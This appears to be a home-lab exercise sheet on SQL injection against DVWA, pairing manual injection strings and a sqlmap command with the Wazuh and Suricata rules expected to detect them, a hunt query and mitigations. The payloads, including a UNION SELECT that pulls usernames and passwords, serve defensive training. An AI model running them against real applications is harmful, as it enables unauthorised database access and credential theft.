# SQL injection against DVWA

| | |
|---|---|
| **Tactic** | Initial Access |
| **Technique** | T1190 Exploit Public-Facing Application |
| **Attacker** | Parrot OS (10.10.10.5) |

> ⚠️ Lab only. Run this exclusively against the isolated lab network described in [01-architecture](../docs/01-architecture.md).

## Objective
Exploit the SQL injection in DVWA on ubuntu-web01 manually and with sqlmap, and compare host-based (Apache log) and network-based (Suricata) detection.

## Attack
```bash
# Manual, in the DVWA 'SQL Injection' page (security: low)
1' OR '1'='1
1' UNION SELECT user, password FROM users -- -
# Automated (copy the PHPSESSID cookie from the browser)
sqlmap -u "http://10.10.10.20/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="security=low; PHPSESSID=<id>" --batch --dbs
```

## Expected detection
| Source | Rule | Expected |
|---|---|---|
| Apache access log | **31103** / 31106 | SQL injection attempt patterns in the URL |
| Apache access log | 31151 | Burst of 400s from sqlmap probing |
| Suricata | 86601 | `ET WEB_SERVER` / `ET SCAN Sqlmap SQL Injection Scan` signatures |
| FIM (syscheck) | 550/554 | Only if a web shell is written to `/var/www/html` |

## Hunt
```
agent.name:ubuntu-web01 and rule.groups:(attack or sql_injection)
```
Pivot: take the source IP and check every other alert from it during the same hour.

## Mitigation
- Parameterised queries (the actual fix); DVWA *impossible* level shows the secure code.
- WAF (ModSecurity + OWASP CRS) as defence in depth.
- Least-privilege DB account for the web app.

## My results  <!-- fill in after running the exercise -->

- **Date run:**
- **Detected?** ☐ Yes ☐ Partially ☐ No
- **Rule IDs that fired:**
- **Time from attack to alert:**
- **Screenshots:** `evidence/03-web-sqli/` (attack terminal, Wazuh alert, alert JSON)
- **What I learned / what I'd tune:**
